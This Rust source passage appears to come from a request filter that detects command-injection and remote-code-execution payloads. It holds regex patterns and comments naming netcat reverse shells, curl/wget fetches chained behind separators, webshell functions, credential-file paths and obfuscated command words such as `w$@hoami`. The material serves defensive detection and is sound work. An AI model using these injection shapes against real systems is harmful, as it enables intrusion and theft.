    const fn line_tails(&self) -> Tails<'_> {
        Tails {
            tail: &self.line_tail,
            subshell: &self.subshell_line_tail,
            with_argument: &self.with_argument,
        }
    }

    /// Shape 8, 9, 10, 11 or 14 matches `value`.
    fn matches(&self, value: &str) -> bool {
        value.contains([';', '&', '|', '`', '\r', '\n'])
            && (self.chain_matches(value)
                || self.pipe_matches(value)
                || self.line_matches(value)
                || self.split_matches(value)
                || self.prefixed_matches(value)
                || self.padded_separator_matches(value))
    }

    /// Whether a command written as one comma term of a brace expansion
    /// (`{cat,/etc/x}`, see [`command_word::BraceList`]) counts: an
    /// alternative is empty, so the braces only disguise; or the name is one
    /// of branch (a)'s, which nothing but a command is called; or the other
    /// alternatives, as the name's arguments, are what shape 14 asks behind
    /// it. A field list in braces that starts with a command-named word and
    /// goes on with plain words stays clean.
    fn brace_list_matches(&self, value: &str, word: &CommandWord, list: command_word::BraceList) -> bool {
        let name = word.name();
        list.empty_alternative
            || UNAMBIGUOUS_NAMES.contains(&name)
            || value.get(list.rest.0..list.rest.1).is_some_and(|rest| {
                let mut command = String::with_capacity(name.len() + 1 + rest.len());
                command.push_str(name);
                command.push(' ');
                command.extend(rest.chars().map(|c| if c == ',' { ' ' } else { c }));
                self.argument_tail.is_match(&command)
            })
    }

    /// Shape 14 (B115): a chain run (one or two of `;` and `&`, or `||`) or a
    /// lone pipe that follows no separator char, with or without a run of
    /// spaces, tabs and invisible non-blanks in front of it, then the
    /// prefixes, then [`RCE_001_ARGUMENT_TAIL`]. The head is the one the
    /// glued run asks: for a chain run any char that is neither blank, a
    /// separator nor an invisible non-blank, as (h1) asks; for a pipe a head
    /// of shapes 4 and 8 ((h2)), since a pipe behind a word is how tables and
    /// field lists are written. A backtick is no separator here (it opens a
    /// code span in Markdown), and neither is the `;` that closes a character
    /// reference. Prefixes that were cut count as a command the tail matches.
    ///
    /// Each separator is found once and tried with its run of one and two
    /// chars; the blank run is read back from its own separator only, the
    /// chain head is one char, and the pipe heads are bounded or read back to
    /// their nearest delimiter, which no other head holds; the prefixes are
    /// read under the walk's own scan (see [`command_word`]). Behind prefixes
    /// read through code the command also needs a flag or a path, as in
    /// shapes 11 to 13; behind them, the last runner word, which may be a
    /// command itself (`exec ~root`), is tried as the command too.
    fn padded_separator_matches(&self, value: &str) -> bool {
        let bytes = value.as_bytes();
        let scan = PrefixScan::default();
        value.match_indices([';', '&', '|']).any(|(at, _)| {
            if at
                .checked_sub(1)
                .and_then(|k| bytes.get(k))
                .is_some_and(|&b| matches!(b, b';' | b'&' | b'|' | b'`'))
                || (bytes.get(at) == Some(&b';') && closes_a_reference(bytes, at))
            {
                return false;
            }
            let Some(front) = value.get(..at) else {
                return false;
            };
            let head_end = lane1_match::start_of_trailing(front, |c| {
                lane1_match::is_inline_blank(c) || lane1_match::is_invisible_non_blank(c)
            });
            let next = bytes.get(at + 1).copied();
            let (pipe, lengths): (bool, &[usize]) = match (bytes.get(at), next) {
                (Some(b'|'), Some(b'|')) => (false, &[2]),
                (Some(b'|'), _) => (true, &[1]),
                (_, Some(b';' | b'&')) => (false, &[1, 2]),
                _ => (false, &[1]),
            };
            let head = if pipe {
                lane1_match::token_head_ends_at(value, head_end)
                    || lane1_match::value_like_head_ends_at(value, head_end)
                    || words_from_value_start_end_at(value, head_end)
            } else {
                front
                    .get(..head_end)
                    .and_then(|f| f.chars().next_back())
                    .is_some_and(|c| {
                        !c.is_whitespace()
                            && !matches!(c, ';' | '&' | '|' | '`')
                            && !lane1_match::is_invisible_non_blank(c)
                    })
            };
            head && lengths.iter().any(|&len| {
                let command = at + len + blanks_after(bytes, at + len);
                let tail = |rest: &str| starts_like_a_tail(rest) && self.argument_tail.is_match(rest);
                value.get(command..).is_some_and(tail)
                    || command_word::behind_prefixes(bytes, command, &scan).is_some_and(|prefixes| {
                        // Behind prefixes read through code, as shapes 11 to
                        // 13 ask: a command with a flag or a path.
                        let asked =
                            |rest: &str| tail(rest) && (!prefixes.through_code || self.with_argument.is_match(rest));
                        prefixes.cut
                            || prefixes.rest(value).is_some_and(asked)
                            || prefixes.runner.and_then(|at| value.get(at..)).is_some_and(asked)
                    })
            })
        })
    }

    /// Branch (h1): a `;`, `&` or backtick separator (one or two) or `||` right
    /// behind a char that is neither blank nor a separator, then the tail. The
    /// first `&` of a padded ` && ` is not the char in front of the second,
    /// and the `;` that closes a character reference (`&quot;`, `&#59;`) is no
    /// separator: HTML-escaped text (`{&quot;id&quot;:5}`, `User&nbsp;id`)
    /// stays clean, and an XML body's references are read through its members.
    fn chain_matches(&self, value: &str) -> bool {
        let bytes = value.as_bytes();
        let scan = PrefixScan::default();
        value.match_indices([';', '&', '`', '|']).any(|(at, _)| {
            value
                .get(..at)
                .and_then(|front| front.chars().next_back())
                .is_some_and(|c| !c.is_whitespace() && !matches!(c, ';' | '&' | '|' | '`'))
                && !(bytes.get(at) == Some(&b';') && closes_a_reference(bytes, at))
                && chain_lengths(bytes, at).any(|len| tail_matches(self.chain_tails(), value, at + len, &scan))
        })
    }

    /// Branch (h2): a lone `|` behind a head of two or more words that starts
    /// at the value, then the tail. A `||` is (h1)'s: its first `|` has no
    /// command behind it, and its second has a `|` in front.
    fn pipe_matches(&self, value: &str) -> bool {
        let scan = PrefixScan::default();
        value.match_indices('|').any(|(bar, _)| {
            tail_matches(self.chain_tails(), value, bar + 1, &scan) && words_from_value_start_end_at(value, bar)
        })
    }

    /// Branch (h3): a line break behind a head of two or more words that starts
    /// at the value, with blanks other than a line break between them and line
    /// blanks after it, then the line tail. As in shape 5, the break the
    /// pattern names is the first of the run of line blanks in front of the
    /// command, and each such run is read once.
    fn line_matches(&self, value: &str) -> bool {
        let bytes = value.as_bytes();
        let scan = PrefixScan::default();
        let mut from = 0;
        while let Some(found) = bytes
            .get(from..)
            .and_then(|rest| rest.iter().position(|&b| b == b'\r' || b == b'\n'))
        {
            let first_break = from + found;
            let command = first_break
                + 1
                + bytes
                    .get(first_break + 1..)
                    .unwrap_or_default()
                    .iter()
                    .take_while(|&&b| matches!(b, b'\r' | b'\n' | b' ' | b'\t' | 0x0b | 0x0c))
                    .count();
            if command_tail_matches(self.line_tails(), value, command, &scan)
                && value.get(..first_break).is_some_and(|front| {
                    // The blanks in front of the break hold no line break; a
                    // break in front of them ends the head empty.
                    let head_end = front
                        .char_indices()
                        .rev()
                        .find(|&(_, c)| !c.is_whitespace() || c == '\r' || c == '\n')
                        .map_or(0, |(at, c)| at + c.len_utf8());
                    words_from_value_start_end_at(value, head_end)
                })
            {
                return true;
            }
            from = command;
        }
        false
    }

    /// Shape 9: a `;`, `&`, `|`, backtick or line break, the spaces and tabs
    /// after it, then a word of `[A-Za-z0-9_'"\\^$@*!{}()]` that the shell's
    /// quote removal ([`without_shell_quoting`]) changes into a command name,
    /// and no word char or `.` behind the word.
    ///
    /// A word changes only when it holds a `$`, or a quoting byte that is
    /// neither its first nor its last byte, so only such a word is copied.
    fn split_matches(&self, value: &str) -> bool {
        let bytes = value.as_bytes();
        value.match_indices([';', '&', '|', '`', '\r', '\n']).any(|(at, _)| {
            let start = at + 1 + blanks_after(bytes, at + 1);
            let word_len = bytes
                .get(start..)
                .unwrap_or_default()
                .iter()
                .take_while(|&&b| is_command_word_byte(b))
                .count();
            let Some(word) = value.get(start..start + word_len) else {
                return false;
            };
            if !may_change_under_quote_removal(word.as_bytes()) {
                return false;
            }
            without_shell_quoting(word).is_some_and(|mut joined| {
                if let Some(next) = value.get(start + word_len..).and_then(|rest| rest.chars().next()) {
                    joined.push(next);
                }
                self.split.is_match(&joined)
            })
        })
    }

    /// Shape 10 (B109): a `;`, `&`, `|`, backtick or line break (but the line
    /// feed of a line continuation, which separates nothing), then the
    /// prefixes a shell reads in front of a command, then a command word that
    /// is a command name once its quotes are removed (see [`command_word`]).
    /// A word that quoting, an ANSI-C escape or an empty expansion hid is
    /// enough. A word quoted whole, or one only backslashes in front of its
    /// letters changed, also needs (h1)'s separator run, glued to a char that
    /// is neither blank nor a quote ([`quoted_word_head_ends_at`]), and the
    /// end of a command or an argument behind it
    /// ([`Self::quoted_word_tail_matches`]): a quoted field and a regular
    /// expression's `\d\d` read the same way. Prefixes that were cut (see
    /// [`command_word`]) count as a hidden command name behind them.
    fn prefixed_matches(&self, value: &str) -> bool {
        let bytes = value.as_bytes();
        let scan = PrefixScan::default();
        value.match_indices([';', '&', '|', '`', '\r', '\n']).any(|(at, _)| {
            !command_word::continues_a_line(bytes, at)
                && command_word::after_separator(bytes, at, &scan).is_some_and(|behind| match behind {
                    Behind::Cut => true,
                    Behind::Word(word) => match word.disguise {
                        Disguise::Plain => false,
                        Disguise::Hidden => {
                            self.split.is_match(word.name())
                                && word.list.is_none_or(|list| self.brace_list_matches(value, &word, list))
                        }
                        Disguise::WholeQuoted | Disguise::Escaped => {
                            self.split.is_match(word.name())
                                && quoted_word_head_ends_at(value, at)
                                && self.quoted_word_tail_matches(value, &word)
                        }
                    },
                })
        })
    }

    /// What shape 10 asks behind a command word quoted whole or escaped: the
    /// spaces and tabs behind it, then the end of the value, a `"` or a
    /// backslash (the end of the JSON string the value sits in, or a
    /// JSON-escaped quote), a `&`, backtick, `<` or `>`, or a `)` that closes
    /// a subshell among its prefixes; or shape 6's argument, behind any
    /// command name if the word is escaped and behind shape 6's names if it
    /// is quoted. A `;`, `|` or line break is not an end: it is what a list or
    /// a row of quoted fields puts behind each field (`name;"id";"cat"`). Nor
    /// is the JSON string's end behind a word that starts with one of JSON's
    /// own escapes (`{"l":"a;\nb;\nc"}`).
    fn quoted_word_tail_matches(&self, value: &str, word: &CommandWord) -> bool {
        let rest = value.get(word.end..).unwrap_or_default();
        let ends = match rest.trim_start_matches([' ', '\t']).as_bytes().first() {
            None | Some(b'&' | b'`' | b'<' | b'>') => true,
            Some(b'"' | b'\\') => !word.json_escape_first,
            Some(b')') => word.in_subshell,
            _ => false,
        };
        ends || ((word.disguise == Disguise::Escaped || QUOTED_ARGUMENT_NAMES.contains(&word.name()))
            && self.quoted_argument.is_match(rest))
    }
}

/// Whether one of shape 8 (h1)'s separator runs ends at `at`: one or two of
/// `;`, `&` and a backtick, or `||`, right behind a char that is neither a
/// blank, a separator nor a quote, and not a `;` that closes a character
/// reference. A quote in front of the run is a quoted field's (`"a";"id"`).
fn quoted_word_head_ends_at(value: &str, at: usize) -> bool {
    let bytes = value.as_bytes();
    [1, 2].into_iter().any(|len| {
        (at + 1).checked_sub(len).is_some_and(|start| {
            chain_lengths(bytes, start).any(|run| run == len)
                && value
                    .get(..start)
                    .and_then(|front| front.chars().next_back())
                    .is_some_and(|c| !c.is_whitespace() && !matches!(c, ';' | '&' | '|' | '`' | '\'' | '"'))
                && !(bytes.get(start) == Some(&b';') && closes_a_reference(bytes, start))
        })
    })
}

/// Shape 6's command names, the ones a command word quoted whole may carry
/// shape 6's argument behind in shape 10.
const QUOTED_ARGUMENT_NAMES: [&str; 22] = [
    "whoami", "uname", "curl", "wget", "nc", "ncat", "netcat", "nmap", "bash", "zsh", "sh", "python", "python2",
    "python3", "perl", "ruby", "php", "cat", "rm", "chmod", "base64", "mkfifo",
];

/// `tails` match where the spaces and tabs behind `after` end. `scan` is the
/// walk's (see [`PrefixScan`]).
fn tail_matches(tails: Tails<'_>, value: &str, after: usize, scan: &PrefixScan) -> bool {
    command_tail_matches(tails, value, after + blanks_after(value.as_bytes(), after), scan)
}

/// Shape 8's tail matches at `command`, or shape 11's behind the prefixes
/// that start there (see [`command_word::behind_prefixes`]): the same tail,
/// or, behind a subshell, a command its `)` ends, and behind prefixes read
/// through code only with an argument; or the prefixes were cut, which counts
/// as a command the tail matches. `scan` is the walk's.
fn command_tail_matches(tails: Tails<'_>, value: &str, command: usize, scan: &PrefixScan) -> bool {
    value
        .get(command..)
        .is_some_and(|rest| tails.match_at_start(rest, false))
        || command_word::behind_prefixes(value.as_bytes(), command, scan).is_some_and(|prefixes| {
            prefixes.cut
                || prefixes
                    .rest(value)
                    .is_some_and(|rest| tails.match_behind(rest, &prefixes))
        })
}

/// The lengths, 1 or 2, of shape 8 (h1)'s separators that start at `at`: one
/// or two of `;`, `&` and a backtick, or `||`.
fn chain_lengths(bytes: &[u8], at: usize) -> impl Iterator<Item = usize> {
    let is_chain = |b: Option<&u8>| matches!(b, Some(b';' | b'&' | b'`'));
    let (first, second) = (bytes.get(at), bytes.get(at + 1));
    let one = is_chain(first);
    let two = (is_chain(first) && is_chain(second)) || (first == Some(&b'|') && second == Some(&b'|'));
    [(one, 1), (two, 2)]
        .into_iter()
        .filter_map(|(holds, len)| holds.then_some(len))
}

/// Whether the `;` at `at` closes a character reference: one or more ASCII
/// letters, digits or `#` in front of it, and a `&` in front of those. Reads
/// back over that run only, which ends at the char in front of it, so no two
/// `;` read the same bytes.
fn closes_a_reference(bytes: &[u8], at: usize) -> bool {
    let front = bytes.get(..at).unwrap_or_default();
    let name = front
        .iter()
        .rev()
        .take_while(|&&b| b.is_ascii_alphanumeric() || b == b'#')
        .count();
    name > 0 && front.len().checked_sub(name + 1).and_then(|amp| front.get(amp)) == Some(&b'&')
}

/// The number of spaces and tabs that start `bytes[from..]`.
fn blanks_after(bytes: &[u8], from: usize) -> usize {
    bytes
        .get(from..)
        .unwrap_or_default()
        .iter()
        .take_while(|&&b| b == b' ' || b == b'\t')
        .count()
}

/// Whether `rest` can start a tail of shape 8: a command (a lowercase letter)
/// or shape 6's quoted word (a quote, or the backslash of a JSON-escaped one).
/// Spares a regex call at most separators.
fn starts_like_a_tail(rest: &str) -> bool {
    rest.as_bytes()
        .first()
        .is_some_and(|b| b.is_ascii_lowercase() || matches!(b, b'\'' | b'"' | b'\\'))
}

/// A delimiter that ends shape 8's head, read backwards: a value opener
/// (`"`, `'`, `=`), a separator (`;`, `|`, `&`, backtick) or a line break.
const fn is_head_delimiter(c: char) -> bool {
    matches!(c, '"' | '\'' | '=' | ';' | '|' | '&' | '`' | '\r' | '\n')
}

/// Whether shape 8's head of two or more words ends at `end`: the chars in
/// front of `end` back to the nearest delimiter are not empty, the last is not
/// blank, a blank follows a char that is not, and that delimiter is a value
/// opener (`"`, `'`, `=`) or the start of the value. This is
/// `(?:^|["'=])HEAD` ending at `end`: the anchor of a match is the nearest
/// delimiter, since the head holds none.
fn words_from_value_start_end_at(value: &str, end: usize) -> bool {
    let Some(front) = value.get(..end) else {
        return false;
    };
    let mut chars = front.chars().rev();
    if !chars
        .next()
        .is_some_and(|c| !c.is_whitespace() && !is_head_delimiter(c))
    {
        return false;
    }
    // Read backwards: a blank seen, then a char that is not blank in front of
    // it, makes two words.
    let (mut blank_seen, mut two_words) = (false, false);
    for c in chars {
        if is_head_delimiter(c) {
            return two_words && matches!(c, '"' | '\'' | '=');
        }
        if c.is_whitespace() {
            blank_seen = true;
        } else if blank_seen {
            two_words = true;
        }
    }
    two_words
}

/// A byte of shape 9's command word: a word byte, a quoting byte, or a byte of
/// an empty expansion.
const fn is_command_word_byte(b: u8) -> bool {
    is_shell_word(b) || is_shell_quoting(b) || matches!(b, b'$' | b'@' | b'*' | b'!' | b'{' | b'}' | b'(' | b')')
}

/// Whether [`without_shell_quoting`] can change the command word `word`: it
/// holds a `$` (an empty expansion), or a quoting byte inside it. A quote that
/// is its first or last byte only wraps it, and a word made only of quotes is
/// no command, so neither is looked at again.
fn may_change_under_quote_removal(word: &[u8]) -> bool {
    word.contains(&b'$')
        || word
            .get(1..word.len().saturating_sub(1))
            .is_some_and(|inner| inner.iter().copied().any(is_shell_quoting))
}

/// Fail-closed compile result (Low-1): see the equivalent comment in
/// `sql_injection.rs` for the full rationale. `None` means the pattern set
/// failed to compile; `check()` then treats every request as a match
/// (fail-closed) instead of falling back to `RegexSet::empty()`, which would
/// match nothing and fail open.
static RCE_SET: LazyLock<Option<RegexSet>> = LazyLock::new(|| RCE_SET_REGEX.build_set());

/// [`RCE_SET`] as declared: its patterns and its lazy DFA cache capacity.
const RCE_SET_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE set",
    patterns: RCE_PATTERNS,
    set: true,
    finds: false,
    dfa_size_limit: RCE_SET_DFA_SIZE_LIMIT,
};

/// [`RCE_SET`]'s lazy DFA cache capacity, per thread. The set fills 7.9 MiB
/// over the DFA stability corpus without a cache clear, and its worst single
/// input (`tok-rce`) 2.8 MiB; at 4 MiB the corpus run gives up. RCE-020 is kept
/// out of it (see [`RCE_020`]): inside, one input built against RCE-020 filled
/// 13.1 MiB on its own.
const RCE_SET_DFA_SIZE_LIMIT: usize = 8 << 20;

/// The lazy DFA cache capacity of each RCE-001 matcher, per thread. Over the
/// DFA stability corpus the base pattern fills 1.05 MiB and the quoted shape
/// 0.55 MiB; at 2 MiB the base pattern thrashed on benign prose.
const RCE_001_DFA_SIZE_LIMIT: usize = 4 << 20;

/// The rule (RCE-001 is 0) each [`RCE_SET`] pattern reports, by set index.
/// RCE-002 (rule 1) is matched by [`lane1_match::rce_002`] instead, and
/// RCE-020 (rule 19) by [`RCE_020_RE`].
const RCE_RULE_OF_SET: [usize; 19] = [0, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 20];

/// RCE-002's rule index.
const RCE_002_RULE: usize = 1;

/// RCE-001's rule index, also reported by its standalone shapes.
const RCE_001_RULE: usize = 0;

const RCE_PATTERNS: &[&str] = &[
    RCE_001,
    // ── RCE-002 — $() command substitution ───────────────────────────────
    // `$ (…)` with a space is NOT command substitution in any shell, so the
    // original `\$\s*\(` only added false positives on prose
    // (`total is $ (USD) 42`). Requiring the tight `$(` and rejecting a
    // following `.`/`(` also clears the single most common benign hit:
    // jQuery (`$(document).ready(…)`, `$('#a').val(1)`).
    //
    // The pattern, `\$\([^)]{1,200}\)(?:$|[^.(])`, is matched in code by
    // `lane1_match::rce_002`: its bounded gap multiplies the states of the
    // set's lazy DFA.
    // ── RCE-003 — backtick command substitution ──────────────────────────
    // `` `[^`]{1,200}` `` matched every markdown inline code span, i.e. a
    // 403 on any doc/comment/issue body. Same value-boundary prefix as
    // RCE-001 (an injected `` `id` `` sits directly behind the value head,
    // a code span in prose does not) plus the requirement that the span
    // actually starts with a command word.
    //
    // The boundary after the command word was `\b[^`]{0,200}` (WB-5, see
    // `lane1_match`): it needs a non-word char after the word's last letter,
    // which is the closing backtick when the run is empty and the run's first
    // char otherwise.
    concat!(
        r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
        r"`[ \t]*(?:/[a-z][a-z0-9/_.-]{0,24}/)?",
        r"(?:cat|ls|dir|id|whoami|uname|wget|curl|nc|ncat|nmap|bash|sh|zsh|python[23]?|perl|ruby|php",
        r"|rm|chmod|mkfifo|echo|base64|touch|mv|cp|dd|env|printenv|hostname|ifconfig|netstat|ps|which",
        r"|system|exec|powershell|cmd)",
        r"(?:`|[^`\w][^`]{0,199}`)",
    ),
    // Sensitive file paths
    r"(?i)/etc/passwd",
    r"(?i)/proc/self",
    r"(?i)/etc/shadow",
    // ── RCE-007 — `&&` chained command ───────────────────────────────────
    // Same value-boundary prefix as RCE-001 (see there), which is what
    // separates an injected `?x=1 && ls` from a pasted transcript
    // (`cd /tmp && ls`) or prose. Because the prefix already does the
    // filtering, a *bare* command with blanks around `&&` is safe to keep
    // here — that is the one shape RCE-001 branch (a)/(b) cannot see. The
    // run in front of `&&` is any blank but a line feed, a CR included. The
    // trailing boundary is WB-2.
    concat!(
        r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})[^\S\n]*"#,
        r"&&[ \t]*(?:cat|ls|wget|curl|bash|sh|nc|nmap|python|perl|ruby|rm|chmod|echo|base64|mkfifo)(?:$|\W)",
    ),
    // PHP opening tag
    r"<\?php",
    // ── RCE-009 — cmd.exe ────────────────────────────────────────────────
    // The bare word blocked every Windows incident ticket that names the
    // binary ("cmd.exe crashed on the CI runner"). An execution attempt is
    // either a full path to the binary or an invocation with a switch.
    // WB-2 ends the first alternative; the boundary of the second always
    // held (WB-3), a non-word char follows `exe` there.
    r"(?i)(?:[\\/]cmd\.exe(?:$|\W)|cmd\.exe[\s\x22']{0,4}[/-][a-z])",
    // ── RCE-010 — PowerShell ─────────────────────────────────────────────
    // Same reasoning: `\bpowershell\b` blocked "run the powershell script".
    // Require the invocation shape (a path, or a switch such as `-nop`,
    // `-enc`, `-w hidden`). WB-2 ends the first alternative, WB-1 opens the
    // second, and its boundary before the switch always held (WB-3).
    r"(?i)(?:[\\/]powershell(?:\.exe)?(?:$|\W)|(?:^|\W)powershell(?:\.exe)?[\s\x22']{0,4}[-/][a-z])",
    // PHP functions commonly used in webshells (WB-1 for these five)
    r"(?i)(?:^|\W)base64_decode\s*\(",
    r"(?i)(?:^|\W)system\s*\(",
    // `exec(` — but not the JavaScript method call `re.exec(s)` /
    // `$exec(`, which is ordinary code in a snippet-sharing or code-review
    // payload. A PHP webshell `exec($_GET['c'])` still fires.
    r"(?i)(?:^|[^\w.$])exec\s*\(",
    r"(?i)(?:^|\W)passthru\s*\(",
    r"(?i)(?:^|\W)shell_exec\s*\(",
    r"(?i)(?:^|\W)popen\s*\(",
    // Windows %SYSTEMROOT%
    r"(?i)%SystemRoot%",
    // ── RCE-018/019 — curl / wget fetching an external URL ───────────────
    // `\bcurl\s+https?://` blocked every API-documentation payload that
    // shows a copy-paste example, which is the single most common body an
    // API/dev-tools product receives. What makes a fetch an attack is that
    // it is *chained onto something else* — a separator in front of it —
    // not that a URL follows the word. The chained form is what RCE-001
    // branch (d) sees too; these keep their own rule id for the flagged
    // variants (`;curl -sk -o /tmp/p https://…`).
    r"(?i)[|;&`][ \t]*curl[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
    r"(?i)[|;&`][ \t]*wget[ \t]+(?:-{1,2}[a-z]{1,12}[ \t]+){0,4}https?://",
    // RCE-020 is matched by [`RCE_020_RE`], outside the set.
    // Interpreter exec flag: `sh -c id`, `bash -c "..."`, `python -c "..."`,
    // `perl -e`, `ruby -e`, `node -e`, `--command`/`-eval` variants. Plain
    // command injection through an interpreter that carries no shell
    // metacharacter otherwise slips past every pattern above. WB-1, WB-2.
    r"(?i)(?:^|\W)(?:sh|bash|zsh|ksh|dash|ash|busybox|python[0-9.]*|perl|ruby|node|nodejs|php|pwsh|powershell)\s+-{1,2}(?:c|e|eval|command)(?:$|\W)",
];

// ── RCE-020 — netcat reverse / bind shell ────────────────────────────────────
// The original `\bnc\b.*-[el]` had an unbounded `.*`: any text containing the
// token `nc` and, anywhere later in the same value, a `-e`/`-l` matched
// (`{"state":"nc","tag":"e-learning"}`). The flag has to belong to the same
// invocation, so it must arrive within a few argument tokens. WB-1, WB-2 (see
// `lane1_match`).
//
// It is a standalone pattern, not a member of [`RCE_SET`]: inside the set its
// token run multiplies the states of the value-boundary prefix that RCE-001,
// RCE-003 and RCE-007 share, so that one 64 KiB input built against it filled
// 13.1 MiB of the set's lazy DFA cache. On its own it fills 0.6 MiB. It runs
// only when no lower rule has matched, on a value that holds the `-` it needs,
// so the rule reported for a value is the same as when it was in the set.
const RCE_020: &str = r"(?i)(?:^|\W)nc(?:at)?[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,4}-[el](?:$|\W)";

/// RCE-020 compiled on its own; `None` fails closed exactly as a failed set does.
static RCE_020_RE: LazyLock<Option<Regex>> = LazyLock::new(|| RCE_020_REGEX.build());

/// [`RCE_020_RE`] as declared, at the default lazy DFA cache capacity.
const RCE_020_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-020",
    patterns: &[RCE_020],
    set: false,
    finds: false,
    dfa_size_limit: DFA_2_MIB,
};

/// RCE-020's rule index.
const RCE_020_RULE: usize = 19;

/// RCE-001's shapes as standalone matchers: the scoped shapes (4 to 9) for
/// every value, and all of them, the base pattern included, for the copy of a
/// value with its word-splitting quotes, empty expansions and line
/// continuations removed.
struct Rce001 {
    base: Regex,
    /// Shapes 4 (pipe) and 5 (line break), shape 7's branch (g), and shapes
    /// 12 and 13.
    separators: SeparatorShape,
    quoted: Regex,
    /// Shape 7's branches (e) and (f).
    pad: Regex,
    /// Shapes 8 to 11 and 14.
    head: MultiTokenHead,
}

impl Rce001 {
    /// Shapes 4 to 14, each only on a value that holds its separator (and, for
    /// shape 6, a quote; for shape 7, the blank it needs).
    fn scoped_shapes_match(&self, value: &str) -> bool {
        self.separators.pipe_matches(value)
            || self.separators.line_matches(value)
            || self.prefixed_separators_match(value)
            || self.separators.prefixed_token_matches(value)
            || (value.contains(['\'', '"'])
                && value.contains([';', '&', '|', '`', '\r', '\n'])
                && self.quoted.is_match(value))
            || (Self::may_hold_a_padded_separator(value)
                && (self.pad.is_match(value) || self.separators.padded_matches(value)))
            || self.head.matches(value)
    }

    /// Shape 12 (B111): shapes 4 and 5's separators behind their heads, then
    /// the prefixes; behind the pipe, shape 8's tail as shape 11 reads it, or
    /// the command shape 4 and branch (a) read unprefixed.
    fn prefixed_separators_match(&self, value: &str) -> bool {
        let tails = self.head.chain_tails();
        self.separators
            .prefixed_matches(value, |rest, in_subshell| tails.match_at_start(rest, in_subshell))
    }

    /// Whether `value` can match shape 7 at all: every branch needs a blank in
    /// `[^\S \t\n]` or, in (g), an invisible non-blank, which is a CR, VT or
    /// FF, another ASCII control but a tab or line feed, or a character that
    /// starts with a byte of at least 0x80, and one of the separators `;`,
    /// `&`, `|` and a backtick.
    fn may_hold_a_padded_separator(value: &str) -> bool {
        value
            .bytes()
            .any(|b| matches!(b, 0x00..=0x08 | 0x0b..=0x1f | 0x7f) || b >= 0x80)
            && value.contains([';', '&', '|', '`'])
    }

    /// Every RCE-001 shape.
    fn any_shape_matches(&self, value: &str) -> bool {
        self.base.is_match(value) || self.scoped_shapes_match(value)
    }
}

/// Compiled from the same constants as the set entry, so the two cannot drift;
/// `None` fails closed exactly as a failed set does.
static RCE_001_MATCHERS: LazyLock<Option<Rce001>> = LazyLock::new(|| {
    Some(Rce001 {
        base: RCE_001_BASE_REGEX.build()?,
        separators: SeparatorShape::build()?,
        quoted: RCE_001_QUOTED_REGEX.build()?,
        pad: RCE_001_PAD_REGEX.build()?,
        head: MultiTokenHead::build()?,
    })
});

/// The RCE-001 regexes as declared; [`SeparatorShape::REGEXES`] has those of
/// shapes 4 and 5.
const RCE_001_BASE_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001",
    patterns: &[RCE_001],
    set: false,
    finds: false,
    dfa_size_limit: RCE_001_DFA_SIZE_LIMIT,
};
const RCE_001_QUOTED_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 quoted shape",
    patterns: &[RCE_001_QUOTED],
    ..RCE_001_BASE_REGEX
};
const RCE_001_PAD_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 padded separator e/f",
    patterns: &[RCE_001_PAD],
    ..RCE_001_BASE_REGEX
};
/// The anchored regexes of shapes 8 to 11, each run only where a command may
/// start, at the default lazy DFA cache capacity.
const RCE_001_HEAD_TAIL_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 multi-token head tail",
    patterns: &[RCE_001_HEAD_TAIL],
    set: false,
    finds: false,
    dfa_size_limit: DFA_2_MIB,
};
const RCE_001_HEAD_LINE_TAIL_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 multi-token head line tail",
    patterns: &[RCE_001_HEAD_LINE_TAIL],
    ..RCE_001_HEAD_TAIL_REGEX
};
const RCE_001_ARGUMENT_TAIL_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 command with an argument behind a separator run",
    patterns: &[RCE_001_ARGUMENT_TAIL],
    ..RCE_001_HEAD_TAIL_REGEX
};
const RCE_001_SPLIT_WORD_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 split command word",
    patterns: &[RCE_001_SPLIT_WORD],
    ..RCE_001_HEAD_TAIL_REGEX
};
const RCE_001_QUOTED_ARGUMENT_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 quoted command word argument",
    patterns: &[RCE_001_QUOTED_ARGUMENT],
    ..RCE_001_HEAD_TAIL_REGEX
};
const RCE_001_SUBSHELL_TAIL_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 command closed by a subshell",
    patterns: &[RCE_001_SUBSHELL_TAIL],
    ..RCE_001_HEAD_TAIL_REGEX
};
const RCE_001_SUBSHELL_LINE_TAIL_REGEX: Lane1Regex = Lane1Regex {
    name: "RCE-001 command closed by a subshell on a new line",
    patterns: &[RCE_001_SUBSHELL_LINE_TAIL],
    ..RCE_001_HEAD_TAIL_REGEX
};

/// `value` with the empty shell expansions, the line continuations and the
/// shell quoting that splits a word removed, or `None` when nothing was
/// removed, so the common case allocates nothing.
///
/// Empty expansions go first (see [`without_empty_expansions`]), so the
/// quoting they leave behind (`wh$'o'ami` becomes `wh'o'ami`, `;"$1"id`
/// becomes `;""id`) is removed as below.
fn without_shell_quoting(value: &str) -> Option<String> {
    let expanded = without_empty_expansions(value);
    let text = expanded.as_deref().unwrap_or(value);
    without_split_quotes(text).or(expanded)
}

/// `value` with the shell expansions that expand to nothing removed, and with
/// the `$` of an ANSI-C quote dropped so `$'…'` reads as a plain `'…'`; `None`
/// when there is neither.
///
/// Outside a function `$@`, `$*` and `$!` (no background job has run) are
/// empty, and so are `$()` and `${}`, so a shell joins `w$@hoami` and
/// `who$()ami` back into `whoami`. An empty pair of backticks expands to
/// nothing as well, but a backtick is also RCE-001's separator and a run of
/// three opens a Markdown code fence, so a pair is dropped only between two
/// word characters (`w``hoami`). The positional parameters `$1` to `$9` are
/// empty in `sh -c '…'` run with no arguments, so they are dropped wherever
